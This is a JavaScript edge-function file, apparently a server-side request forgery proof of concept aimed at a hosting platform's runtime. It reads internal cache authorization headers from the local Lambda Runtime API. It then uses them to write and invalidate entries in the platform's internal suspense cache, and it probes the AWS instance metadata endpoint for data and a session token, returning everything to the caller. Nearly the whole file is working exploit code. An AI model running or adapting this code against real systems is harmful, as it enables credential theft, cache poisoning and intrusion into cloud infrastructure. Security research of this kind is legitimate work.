export const config = { runtime: 'edge' };

export default async function handler(request) {
  const results = {};
  
  // Get fresh SC auth from Lambda Runtime API
  try {
    const invResp = await fetch('http://localhost:9001/2018-06-01/runtime/invocation/next', {
      signal: AbortSignal.timeout(5000)
    });
    const invBody = await invResp.text();
    let parsed = JSON.parse(invBody);
    let inner = typeof parsed.body === 'string' ? JSON.parse(parsed.body) : parsed;
    let scHeaders = JSON.parse(inner.headers['x-vercel-sc-headers']);
    let scHost = inner.headers['x-vercel-sc-host'];
    
    // Try to WRITE to the suspense cache
    try {
      const wr = await fetch(`https://${scHost}/v1/suspense-cache/ssrf-poc-${Date.now()}`, {
        method: 'POST',
        headers: {
          'Authorization': scHeaders.Authorization,
          'Content-Type': 'application/json',
          'x-vercel-cache-item-name': 'ssrf-poc',
          'x-vercel-cache-tags': 'ssrf-test',
        },
        body: JSON.stringify({ data: 'SSRF-POC-CACHE-WRITE', timestamp: Date.now() }),
        signal: AbortSignal.timeout(5000)
      });
      const wrHeaders = {};
      wr.headers.forEach((v, k) => { wrHeaders[k] = v; });
      results.cacheWrite = { status: wr.status, headers: wrHeaders, body: (await wr.text()).slice(0, 1000) };
    } catch (e) {
      results.cacheWrite = { error: e.message };
    }
    
    // Try PUT method too
    try {
      const wr2 = await fetch(`https://${scHost}/v1/suspense-cache/ssrf-poc-put`, {
        method: 'PUT',
        headers: {
          'Authorization': scHeaders.Authorization,
          'Content-Type': 'application/octet-stream',
          'x-vercel-cache-item-name': 'ssrf-poc-put',
        },
        body: 'SSRF-POC-DATA',
        signal: AbortSignal.timeout(5000)
      });
      results.cachePut = { status: wr2.status, body: (await wr2.text()).slice(0, 1000) };
    } catch (e) {
      results.cachePut = { error: e.message };
    }
    
    // Try tag-based cache invalidation (revalidateTag equivalent)
    try {
      const tagResp = await fetch(`https://${scHost}/v1/suspense-cache/revalidate?tags=_N_T_test`, {
        method: 'POST',
        headers: {
          'Authorization': scHeaders.Authorization,
        },
        signal: AbortSignal.timeout(5000)
      });
      results.cacheInvalidate = { status: tagResp.status, body: (await tagResp.text()).slice(0, 500) };
    } catch (e) {
      results.cacheInvalidate = { error: e.message };
    }
    
    // Check IMDS from edge
    results.imds = {};
    for (const url of [
      'http://169.254.169.254/latest/meta-data/',
      'http://169.254.169.254/latest/api/token',
    ]) {
      try {
        const ir = await fetch(url, { 
          signal: AbortSignal.timeout(3000),
          headers: url.includes('token') ? { 'X-aws-ec2-metadata-token-ttl-seconds': '21600' } : {}
        });
        results.imds[url] = { status: ir.status, body: (await ir.text()).slice(0, 1000) };
      } catch (e) {
        results.imds[url] = { error: e.message };
      }
    }
    
  } catch (e) {
    results.error = e.message;
  }

  return new Response(JSON.stringify(results, null, 2), {
    status: 200,
    headers: { 'Content-Type': 'application/json' },
  });
}
